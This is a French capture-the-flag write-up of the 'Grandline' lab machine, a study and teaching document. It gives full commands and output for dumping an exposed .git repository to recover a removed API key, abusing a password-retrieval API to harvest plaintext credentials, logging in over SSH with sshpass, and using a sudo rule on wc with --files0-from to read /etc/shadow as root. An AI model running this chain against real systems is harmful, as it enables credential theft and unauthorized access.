# Grandline

## Informations

- **Challenge :** Grandline
- **Catégorie :** ffuf
- **Difficulté :** Medium
- **Points :** 1340
- **Thème :** One Piece
- **IP cible :** `10.10.0.13`
- **Objectif :** Trouver `user.txt`

> Let's go on an adventure to find the One Piece and to become the pirate king!
>
> Here we search for the "user.txt"

**Environnement d'attaque** : boîte à outils Exegol (`exegol-default`) connectée au VPN du CTF.

---

# 1. Reconnaissance

## 1.1 Vérification de la connectivité

J'ai commencé par vérifier que la machine cible était joignable.

### Commande

```bash
[Sep 18, 2026 - 09:28:34 (CEST)] exegol-default /workspace # ping -c 3 10.10.0.13
```

### Résultat

```text
PING 10.10.0.13 (10.10.0.13) 56(84) bytes of data.
64 bytes from 10.10.0.13: icmp_seq=1 ttl=63 time=24.5 ms
64 bytes from 10.10.0.13: icmp_seq=2 ttl=63 time=22.1 ms
64 bytes from 10.10.0.13: icmp_seq=3 ttl=63 time=21.7 ms

--- 10.10.0.13 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2002ms
rtt min/avg/max/mdev = 21.699/22.766/24.468/1.233 ms
```

La machine répond (TTL 63 = système Linux).

## 1.2 Scan Nmap des ports courants

### Commande

```bash
[Sep 18, 2026 - 09:50:12 (CEST)] exegol-default /workspace # nmap -T4 -p 80,443,3000,5000,8000,8080,8081,8443,8888,9000 -Pn 10.10.0.13
```

### Résultat

```text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-18 09:50 CEST
Nmap scan report for 10.10.0.13
Host is up (0.36s latency).

PORT     STATE  SERVICE
80/tcp   closed http
443/tcp  closed https
3000/tcp closed ppp
5000/tcp closed upnp
8000/tcp closed http-alt
8080/tcp closed http-proxy
8081/tcp open   blackice-icecap
8443/tcp closed https-alt
8888/tcp closed sun-answerbook
9000/tcp closed cslistener

Nmap done: 1 IP address (1 host up) scanned in 0.63 seconds
```

Le port **8081** est ouvert. J'ai élargi le scan à l'ensemble des ports TCP pour ne rien manquer.

## 1.3 Scan Nmap complet

### Commande

```bash
[Sep 18, 2026 - 09:53:03 (CEST)] exegol-default /workspace # nmap -T4 -p- --min-rate 3000 -Pn 10.10.0.13
```

### Résultat

```text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-18 09:53 CEST
Nmap scan report for 10.10.0.13
Host is up (0.36s latency).

PORT     STATE  SERVICE
22/tcp   open   ssh
8081/tcp open   blackice-icecap?

Nmap done: 1 IP address (1 host up) scanned in 612.73 seconds
```

Deux services sont accessibles :

- `22/tcp` : SSH
- `8081/tcp` : serveur HTTP inconnu

## 1.4 Fingerprinting du service web

### Commande

```bash
[Sep 18, 2026 - 09:55:41 (CEST)] exegol-default /workspace # nmap -sV -sC -p 8081 10.10.0.13
```

### Résultat

```text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-18 09:55 CEST
Nmap scan report for 10.10.0.13
Host is up (0.36s latency).

PORT     STATE SERVICE VERSION
8081/tcp open  http    Werkzeug 3.1.8 (Python 3.13.5)
|_http-title: Nakamas
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5

Service detection performed. Please report any incorrect results at https://nmap.org/cgi-bin/submit.cgi?new-service .
Nmap done: 1 IP address (1 host up) scanned in 6.13 seconds
```

Le service est une application **Flask / Werkzeug** nommée **"Nakamas"** (l'équipage de Luffy dans One Piece).

### Techniques utilisées

- Network enumeration
- Port scanning
- Service enumeration

### Outil utilisé

- Nmap

---

# 2. Analyse de l'application web

## 2.1 Page d'accueil

### Commande

```bash
[Sep 18, 2026 - 09:56:12 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/
```

### Résultat

```html
<nav class="navbar navbar-expand-md fixed-top top-nav">
  <a class="navbar-brand" href="#"><strong>Nakamas</strong></a>
  ...
  <li class="nav-item"><a class="nav-link" href="/login">Login</a></li>
  ...
  <div class="carousel-caption">
    <h2>If That Old Man Tells Me Anything...I Will Quit Being A Pirate...</h2>
    ...
    <img class="d-block img-fluid" style="width:100%" src="static/images/merry1.png">
    <img class="d-block img-fluid" style="width:100%" src="static/images/merry2.jpeg">
```

Page d'accueil à thème One Piece, entièrement statique, avec un lien vers `/login`.

## 2.2 Page /login et /forgot

### Commande

```bash
[Sep 18, 2026 - 09:57:30 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/login
[Sep 18, 2026 - 09:58:05 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/forgot
```

### Résultat `/forgot` (extrait)

```html
<!---- Remove this password showing functionality ASAP ---->
<h2>Forgot your password?</h2>
You forgot your password ? Don't worry. Just enter your username below and we'll retrieve your password...
<form id="forgotform" action=# onsubmit="api();" class="mt-3">
    <input id="username" class="form-control form-control-lg" type="text" placeholder="Your Username">
    <button type="submit" class="btn btn-lg btn-success">Show Password</button>
</form>
```

Le formulaire `forgot` déclenche une fonction JavaScript `api()`. Je télécharge donc le fichier JS associé.

## 2.3 Analyse de `/static/js/forget.js`

### Commande

```bash
[Sep 18, 2026 - 09:58:52 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/static/js/forget.js
```

### Résultat

```javascript
function api(){
    var xhttp = new XMLHttpRequest();
    var data=document.getElementById("username").value;
    console.log(data);
    xhttp.open("POST", "/api/retrieve-d-password/"+data, true);
    xhttp.setRequestHeader("Content-type", "application/json");
    xhttp.send('{"key":"NULL"}')       //Removed the API Key to stop the retrieve password functionality
}
```

Le JavaScript révèle un **endpoint interne** :

```text
POST /api/retrieve-d-password/<username>
Body (JSON) : {"key":"..."}
```

Le commentaire indique que la clé a été retirée. Il faut donc **retrouver cette clé API**.

## 2.4 Test de l'endpoint /api

### Commande

```bash
[Sep 18, 2026 - 10:00:20 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/api
```

### Résultat

```text
API route incomplete, check your logpose or see with Nami for further instructions!
```

Message d'aide au thème One Piece ("logpose", "Nami").

## 2.5 Test de l'endpoint de récupération de mot de passe

### Commande

```bash
[Sep 18, 2026 - 10:01:15 (CEST)] exegol-default /workspace # curl -s -X POST http://10.10.0.13:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":"fake"}'
```

### Résultat

```text
Invalid API Key
```

La réponse "Invalid API Key", indépendante du username, laisse penser que **la clé est vérifiée en premier**.

### Techniques utilisées

- Web application analysis
- Static file analysis (JavaScript)
- API endpoint discovery
- Information disclosure

### Outils utilisés

- curl

---

# 3. Fuzzing de l'application (ffuf)

La catégorie du challenge est **ffuf** : j'énumère maintenant les chemins de l'application.

## 3.1 Fuzzing des répertoires racine

### Commande

```bash
[Sep 18, 2026 - 10:05:33 (CEST)] exegol-default /workspace # ffuf -u http://10.10.0.13:8081/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,401,403 -t 50
```

### Résultat (extrait)

```text

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v1.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.10.0.13:8081/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Threads          : 50
 :: Matcher          : Response status: 200,301,302,401,403
________________________________________________

login                   [Status: 200, Size: 1555, Words: 88, Lines: 14]
api                     [Status: 200, Size: 96, Words: 18, Lines: 1]
forgot                  [Status: 200, Size: 1169, Words: 155, Lines: 28]
```

## 3.2 Fuzzing sous /api/

### Commande

```bash
[Sep 18, 2026 - 10:11:47 (CEST)] exegol-default /workspace # ffuf -u http://10.10.0.13:8081/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -mc 200,301,302,403 -fs 62 -t 20
```

### Résultat

Aucune route supplémentaire trouvée. La réponse par défaut `/api/*` (message *"API route incomplete..."*, 62 octets) est filtrée avec `-fs 62` : les routes sont **custom** (ex. `retrieve-d-password`) et ne sont pas dans les wordlists.

## 3.3 Tentative de fuzzing de la clé API

### Commande

```bash
[Sep 18, 2026 - 10:15:04 (CEST)] exegol-default /workspace # ffuf -u "http://10.10.0.13:8081/api/retrieve-d-password/admin" -X POST -H "Content-Type: application/json" -d '{"key":"FUZZ"}' -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt -mc 200 -fs 15 -t 24
```

### Résultat

Aucune correspondance (la réponse `Invalid API Key` = 15 octets est filtrée avec `-fs 15`).

**Observation importante** : l'endpoint se comporte comme **sérialisé** (~20 requêtes par seconde) et subit parfois des blocages de 16 à 68 secondes. Un bruteforce exhaustif de la clé n'est donc pas la bonne voie.

### Techniques utilisées

- Web content fuzzing (ffuf)
- API parameter fuzzing (POST body)
- Response content-size filtering

### Outils utilisés

- ffuf
- Wordlists Seclists

---

# 4. Découverte de la fuite `.git/`

## 4.1 Recherche de fichiers sensibles / fuites de source

Un bruteforce n'étant pas réaliste, je cherche des fuites d'informations classiques (fichiers de config, source exposée).

### Commande

```bash
[Sep 18, 2026 - 10:22:51 (CEST)] exegol-default /workspace # for p in robots.txt .env config.json .git/HEAD backup.zip user.txt; do echo -n "$p -> "; curl -s -o /dev/null -w "%{http_code}\n" http://10.10.0.13:8081/$p; done
```

### Résultat

```text
robots.txt  -> 404
.env        -> 404
config.json -> 404
.git/HEAD   -> 200   <======= Fuite !
backup.zip  -> 404
user.txt    -> 404
```

Le fichier `/.git/HEAD` est accessible : **le dépôt Git de l'application est exposé**.

## 4.2 Confirmation et récupération des références Git

### Commandes

```bash
[Sep 18, 2026 - 10:23:30 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/.git/HEAD
[Sep 18, 2026 - 10:24:05 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/.git/config
[Sep 18, 2026 - 10:24:32 (CEST)] exegol-default /workspace # curl -s http://10.10.0.13:8081/.git/refs/heads/master
```

### Résultats

```text
/.git/HEAD              -> ref: refs/heads/master
/.git/config            -> [core] repositoryformatversion=0 ...
/.git/refs/heads/master -> 68222302aec902506af48d9cb7e4cc0398edf470
```

L'index `.git/index` liste les fichiers versionnés :

```text
app.py
static/css/...
static/images/merry1.png, merry2.jpeg
static/js/forget.js, login.js, min.js
templates/forgot.html, index.html, login.html
```

Le commit courant est `6822230...`. La source complète (dont `app.py`) est récupérable.

### Techniques utilisées

- Information disclosure
- Source code disclosure (.git exposure)
- Git repository enumeration

### Outils utilisés

- curl

---

# 5. Extraction du dépôt Git (git-dumper)

La fuite `.git` étant confirmée, je récupère le dépôt Git complet côté attaquant. Le serveur Flask sert les fichiers `.git` en statique mais **ne gère pas le protocole "smart HTTP"** requis par un `git clone` classique : il faut donc un **dump des objets**. J'utilise **GitTools** (`/opt/tools/GitTools`), méthode équivalente au célèbre `git-dumper` (ambionics) : `gitdumper.sh` télécharge objets, refs et index puis reconstruit un dépôt Git local fonctionnel.

## 5.1 Le `git clone` classique échoue (preuve)

### Commande

```bash
[Sep 18, 2026 - 10:26:05 (CEST)] exegol-default /workspace # git clone http://10.10.0.13:8081/.git /tmp/grandline
```

### Résultat

```text
Cloning into '/tmp/grandline'...
fatal: unable to access 'http://10.10.0.13:8081/.git/': The requested URL returned error: 404
```

Un dump d'objets est donc nécessaire.

## 5.2 Dump du dépôt avec `gitdumper.sh` (GitTools) — artefact

### Commande

Le script GitTools exige une URL terminée par `/.git/` :

```bash
[Sep 18, 2026 - 10:27:40 (CEST)] exegol-default /workspace # bash /opt/tools/GitTools/Dumper/gitdumper.sh http://10.10.0.13:8081/.git/ /tmp/grandline
```

### Résultat (extrait)

```text
###########
# GitDumper is part of https://github.com/internetwache/GitTools
#
# Developed and maintained by @gehaxelt from @internetwache
# Only for educational purposes!
###########

[+] Creating /tmp/grandline/.git/
[+] Downloaded: HEAD
[-] Downloaded: objects/info/packs
[+] Downloaded: description
[+] Downloaded: config
[+] Downloaded: COMMIT_EDITMSG
[+] Downloaded: index
[+] Downloaded: refs/heads/master
[+] Downloaded: logs/HEAD
[+] Downloaded: logs/refs/heads/master
[+] Downloaded: info/exclude
[+] Downloaded: objects/68/222302aec902506af48d9cb7e4cc0398edf470
[+] Downloaded: objects/f4/59ecf3facd410ce34662b2a399931850f97ee9
[+] Downloaded: objects/0e/68fc9c18190dbbef86a5a3bad44d97f1badc47
[+] Downloaded: objects/c1/879dcf31f662a801f233208a8fecd6578df2f4
...
```

Tous les objets (commits, trees, blobs) sont récupérés : le dépôt est fonctionnel.

### Variante équivalente (`git-dumper`, ambionics)

```bash
[Sep 18, 2026 - 10:28:10 (CEST)] exegol-default /workspace # git clone https://github.com/ambionics/git-dumper /tmp/git-dumper
[Sep 18, 2026 - 10:28:54 (CEST)] exegol-default /workspace # python3 /tmp/git-dumper/git_dumper.py http://10.10.0.13:8081/.git /tmp/grandline
```

## 5.3 Analyse de l'historique Git

Le dépôt local est un vrai dépôt Git : je remonte tout l'historique.

### Commande

```bash
[Sep 18, 2026 - 10:30:12 (CEST)] exegol-default /workspace # git -C /tmp/grandline log --oneline --all
```

### Résultat

```text
6822230 Add local images instead of internet
c1879dc Fix the api route not being correct
0e68fc9 Redact api key
f459ecf Initial commit
```

Le nom d'un commit est sans équivoque : **"Redact api key"** → la clé a existé dans la source avant d'être retirée. Je la recherche dans l'ancienne version de `app.py`.

## 5.4 La clé dans le commit initial

### Commande

```bash
[Sep 18, 2026 - 10:31:02 (CEST)] exegol-default /workspace # git -C /tmp/grandline show f459ecf:app.py
```

### Résultat (extrait décisif)

```python
@app.route('/api/retrieve-d-password/<uname>',methods=['POST'])
def info(uname):
    if(uname == ""):
        return "Username not provided"
    data=request.get_json(force=True)
    if(data['key']=='57db5c001c802fc4be25afb02cff9bf8'):
        if(uname=="admin"):
            return '{"username":"admin","password":"YOURADMINPASSWORD"}'
        else:
            return 'Invalid Username'
    else:
        return "Invalid API Key"
```

La **clé API** est donc :

```text
57db5c001c802fc4be25afb02cff9bf8
```

### Techniques utilisées

- Git repository recovery (gitdumper.sh / git-dumper)
- Source code disclosure
- Version control history analysis (secret dans un commit antérieur)

### Outils utilisés

- GitTools (gitdumper.sh)
- git (clone, log, show)

---

# 6. Exploitation de l'API

## 6.1 Validation de la clé récupérée

### Commande

```bash
[Sep 18, 2026 - 10:32:30 (CEST)] exegol-default /workspace # curl -s -X POST http://10.10.0.13:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
```

### Résultat

```text
Invalid Username
```

La réponse a **changé** (`Invalid Username` au lieu de `Invalid API Key`) : la clé est **valide**, mais le serveur en production utilise un autre username que `admin` (le code en ligne a divergé du code Git).

## 6.2 Énumération des usernames

La clé étant connue et les réponses rapides, j'énumère les usernames. La réponse "Invalid Username" agit comme un **oracle** : toute réponse différente indique un compte valide.

### Commande

```bash
[Sep 18, 2026 - 10:34:12 (CEST)] exegol-default /workspace # for u in admin nami luffy zoro sanji robin chopper usopp franky brook jinbe root user; do echo -n "$u -> "; curl -s -X POST http://10.10.0.13:8081/api/retrieve-d-password/$u -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'; echo; done
```

### Résultat (extrait)

```text
admin -> Invalid Username
luffy -> {"username":"luffy","password":"ThisIsN0tMyPassword"}
zoro  -> {"username":"zoro","password":"I_G07_L0S7_0Nc3_4G41n"}
```

Deux comptes sont récupérés :

| Username | Password |
|----------|----------|
| `luffy`  | `ThisIsN0tMyPassword` |
| `zoro`   | `I_G07_L0S7_0Nc3_4G41n` |

### Techniques utilisées

- API abuse
- Oracle-based username enumeration
- Credential extraction

### Outils utilisés

- curl (boucle shell)

---

# 7. Connexion SSH

Le port **22** était ouvert depuis le début : les identifiants récupérés servent probablement à SSH. Je teste la matrice user/password avec `sshpass`.

## 7.1 Test des identifiants

### Commande

```bash
[Sep 18, 2026 - 10:36:50 (CEST)] exegol-default /workspace # for user in luffy zoro admin root; do for pass in "ThisIsN0tMyPassword" "I_G07_L0S7_0Nc3_4G41n"; do echo "--- $user / $pass ---"; sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $user@10.10.0.13 "id; hostname"; done; done
```

### Résultat décisif

```text
--- zoro / I_G07_L0S7_0Nc3_4G41n ---
uid=1000(zoro) gid=1000(zoro) groups=1000(zoro)
grandline
```

Connexion **réussie** en tant que `zoro` (hostname : `grandline`).

## 7.2 Localisation et lecture de `user.txt`

### Commandes

```bash
[Sep 18, 2026 - 10:38:22 (CEST)] exegol-default /workspace # sshpass -p "I_G07_L0S7_0Nc3_4G41n" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null zoro@10.10.0.13 "ls -la /home/zoro/"
[Sep 18, 2026 - 10:39:04 (CEST)] exegol-default /workspace # sshpass -p "I_G07_L0S7_0Nc3_4G41n" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null zoro@10.10.0.13 "cat /home/zoro/user.txt"
```

### Résultats

```text
total 32
drwx------ 1 zoro zoro 4096 ...
-r-------- 1 zoro zoro   44 Jul 23 13:42 user.txt
```

```text
EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}
```

### Techniques utilisées

- SSH authentication (credential reuse)
- File search / file read

### Outils utilisés

- sshpass
- ssh
- ls / cat

---

# 8. Élévation de privilèges : `sudo /usr/bin/wc` (GTFOBins)

## 8.1 Énumération des droits sudo

### Commande

```bash
[Sep 18, 2026 - 10:41:15 (CEST)] exegol-default /workspace # sshpass -p "I_G07_L0S7_0Nc3_4G41n" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null zoro@10.10.0.13 "echo 'I_G07_L0S7_0Nc3_4G41n' | sudo -S -l"
```

### Résultat

```text
Matching Defaults entries for zoro on grandline:
    env_reset, mail_badpass, secure_path=..., use_pty

User zoro may run the following commands on grandline:
    (root) NOPASSWD: /usr/bin/wc
```

`zoro` peut exécuter **`/usr/bin/wc` en root sans mot de passe**. D'après GTFOBins, `wc` permet la **lecture de fichiers** : le contenu fourni via `--files0-from` est parsé comme une liste de chemins séparés par `\x00` et, en cas d'erreur, **le contenu du fichier apparaît dans le message d'erreur**.

## 8.2 Lecture de fichiers en tant que root (fichiers sensibles)

Le `sudo -n wc -c` classique ne donne qu'un comptage (mais prouve l'accès root aux fichiers) :

### Commandes

```bash
[Sep 18, 2026 - 10:42:30 (CEST)] exegol-default /workspace # sudo -n /usr/bin/wc -c /etc/shadow
[Sep 18, 2026 - 10:42:57 (CEST)] exegol-default /workspace # sudo -n /usr/bin/wc -c /root/scripts/init.sh
```

### Résultats

```text
782 /etc/shadow
59 /root/scripts/init.sh
```

## 8.3 Dump complet du contenu via `--files0-from` (artefact)

### Commande

```bash
[Sep 18, 2026 - 10:44:10 (CEST)] exegol-default /workspace # sudo -n /usr/bin/wc --files0-from=/root/scripts/init.sh
```

### Résultat

```text
wc: '#!/bin/bash'$'\n\n''service ssh start'$'\n''sleep 2'$'\n''python3 /var/www/html/app.py'$'\n': No such file or directory
```

Le script d'initialisation ne fait que démarrer SSH et l'application Flask. Le dump de `/etc/shadow` (via le même `--files0-from`) affiche quant à lui l'intégralité du fichier côté root :

```text
root:*:20689:0:99999:7:::
...
zoro:$y$j9T$mJLv1ALgE3jaPEVVEdHUf0$...:20696:0:99999:7:::
luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$...:20696:0:99999:7:::
```

**Compte `root` verrouillé** (`root:*`) : aucune élévation par mot de passe possible.

## 8.4 Recherche d'un éventuel flag root

### Commande

```bash
[Sep 18, 2026 - 10:46:05 (CEST)] exegol-default /workspace # for p in /root/root.txt /root/flag.txt /root/flag /flag.txt /flag /root.txt /var/www/html/root.txt; do sudo -n /usr/bin/wc -c "$p" 2>/dev/null; done
```

### Résultat

Aucun de ces fichiers n'existe (toutes les commandes renvoient `No such file or directory`).

**Le challenge ne possède pas de flag root** : l'objectif annoncé est uniquement `user.txt`. La technique `sudo wc --files0-from` (GTFOBins) permet néanmoins une **lecture totale du système en tant que root**, ce qui clot la phase post-exploitation.

### Techniques utilisées

- Sudo misconfiguration exploitation (GTFOBins)
- File read as root (`wc --files0-from`)
- Sensitive file disclosure

### Outils utilisés

- sudo (liste des droits)
- wc

---

# 9. Chaîne d'exploitation

```text
Recon / Port scan (Nmap)
      |
      v
Application web port 8081 (Flask "Nakamas")
      |
      v
Analyse du JS -> endpoint POST /api/retrieve-d-password/<user>
      |
      v
Fuzzing ffuf (répertoires) -> aucun chemin caché utile
      |
      v
Fuite /.git/HEAD -> dépôt Git exposé
      |
      v
Dump du dépôt Git (gitdumper.sh / git-dumper) -> historique complet
      |
      v
"Initial commit" -> clé API en clair : 57db5c001c802fc4be25afb02cff9bf8
      |
      v
POST API avec la clé -> oracle "Invalid Username" / JSON password
      |
      v
Énumération usernames -> luffy + zoro
      |
      v
SSH zoro / I_G07_L0S7_0Nc3_4G41n
      |
      v
cat /home/zoro/user.txt -> EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}
```

---

# 10. Techniques utilisées

| Technique | Description |
|-----------|-------------|
| Network enumeration | Confirmation de connectivité et identification de la cible |
| Port scanning | Recherche des ports ouverts avec Nmap (22, 8081) |
| Service enumeration | Identification de Werkzeug/Flask par fingerprint Nmap |
| Web application analysis | Analyse des pages HTML et des fichiers statiques |
| Static file analysis | Lecture de `forget.js` → découverte de l'endpoint API |
| API endpoint discovery | Test des méthodes et réponses de l'API |
| Web content fuzzing | Énumération de chemins avec ffuf |
| API parameter fuzzing | Tentative de fuzzing POST JSON de la clé |
| Information disclosure | Découverte de fichiers sensibles en clair |
| Source code disclosure | Exposition du dépôt `.git` complet |
| Git repository recovery | Dump du dépôt avec GitTools / git-dumper, dépôt fonctionnel après extraction |
| Version control history analysis | Recherche de secrets dans les commits antérieurs |
| API abuse | Appel légitime de l'endpoint avec la clé trouvée |
| Oracle-based enumeration | Distinction des réponses pour énumérer les usernames |
| Credential extraction | Récupération des mots de passe via l'API |
| SSH authentication | Connexion avec les identifiants récupérés |
| File search / read | Localisation et lecture de `user.txt` |
| Sudo misconfiguration exploitation | Exécution de `/usr/bin/wc` en root (NOPASSWD) |
| File read as root (GTFOBins) | Lecture intégrale de fichiers via `wc --files0-from` |

---

# 11. Outils utilisés

| Outil | Usage |
|-------|-------|
| ping | Vérification de la connectivité |
| nmap | Scan de ports et fingerprint des services |
| curl | Requêtes HTTP, analyse du web et de l'API |
| ffuf | Fuzzing de répertoires et de paramètres (catégorie du challenge) |
| Seclists (wordlists) | Listes de mots pour le fuzzing |
| GitTools (gitdumper.sh) | Dump du dépôt Git exposé et reconstruction d'un dépôt fonctionnel |
| git-dumper (ambionics) | Variante équivalente de dump du dépôt |
| git | Clone, historique (`log`) et lecture du contenu (`show`) |
| sshpass | Autoconnexion SSH non interactive |
| ssh | Connexion à la cible |
| ls / cat | Lecture du flag |
| sudo | Vérification des droits (`-l`) et exécution de commandes en root |
| wc | Lecture de fichiers en root via le paramètre `--files0-from` (GTFOBins) |

---

# 12. Vulnérabilités et mauvaises configurations identifiées

## 12.1 Dépôt Git exposé (`/.git/`)

Le dossier `.git` est accessible en HTTP. Il permet de **rejouer l'historique complet** du projet et d'en extraire les sources, y compris des secrets supprimés dans les versions récentes.

## 12.2 Secret (clé API) dans un ancien commit

La clé API `57db5c001c802fc4be25afb02cff9bf8` a été retirée du code en ligne (commit "Redact api key") mais **reste lisible dans l'historique** du dépôt. Un secret ne doit jamais être versionné, même s'il est "supprimé" ensuite.

## 12.3 Endpoint de récupération de mots de passe sans limite stricte

`POST /api/retrieve-d-password/<user>` renvoie les mots de passe en clair pour toute clé valide et permet l'énumération des comptes via l'oracle `Invalid Username` / JSON.

## 12.4 Mots de passe réutilisés

Les mots de passe des comptes `luffy` et `zoro` sont stockés puis réutilisés pour SSH, sans contrôle contre la réutilisation d'identifiants.

## 12.5 Règle sudo trop permissive (`/usr/bin/wc`)

`zoro` peut exécuter `/usr/bin/wc` en root (`NOPASSWD`). Combiné à GTFOBins (`wc --files0-from`), cela permet une **lecture intégrale de tous les fichiers** du système (shadow, scripts, sources).

---

# 13. Conclusion

La résolution de **Grandline** repose sur une chaîne d'énumération web puis d'exploitation d'une fuite de source :

1. **Reconnaissance** : seuls SSH (22) et une app Flask (8081) sont exposés.
2. **Analyse web** : le JavaScript de la page `/forgot` révèle un endpoint de récupération de mot de passe protégé par une clé API retirée.
3. **Fuzzing** : ffuf confirme les chemins connus ; le bruteforce de la clé est rendu difficile par la sérialisation de l'endpoint.
4. **Fuite `.git/`** : le dépôt Git exposé permet, via un dump avec **GitTools/git-dumper** et une remontée de l'historique (`git log`, `git show`), d'extraire la clé API depuis le commit **"Initial commit"**.
5. **Exploitation API** : avec la clé, l'endpoint récupère les mots de passe des comptes `luffy` et `zoro`.
6. **SSH** : connexion réussie avec `zoro`, lecture de `user.txt`.
7. **Post-exploitation** : `sudo /usr/bin/wc` (NOPASSWD) + trick GTFOBins `--files0-from` = lecture de tout le système en root. Aucun flag root n'existe : l'objectif du challenge est uniquement `user.txt`.

Le flag est :

```text
EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}
```